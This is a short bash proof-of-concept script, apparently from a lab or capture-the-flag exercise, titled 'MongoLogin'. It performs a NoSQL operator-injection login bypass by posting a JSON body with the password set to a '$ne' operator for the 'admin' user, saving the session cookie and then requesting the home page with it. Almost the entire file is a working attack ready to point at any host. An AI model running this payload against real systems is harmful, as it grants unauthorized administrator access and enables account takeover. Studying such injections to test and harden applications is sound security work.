#!/bin/bash
# MongoLogin - NoSQL operator injection against a raw findOne
TARGET="${1:?usage: ./poc.sh <host:port>}"

# express.json() is registered before the urlencoded parser, so the JSON body
# carries the nested operator where the form trick stays a literal key
curl -s -X POST "http://$TARGET/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":"x"}}' -i -c cookie.txt
curl -s -b cookie.txt "http://$TARGET/"
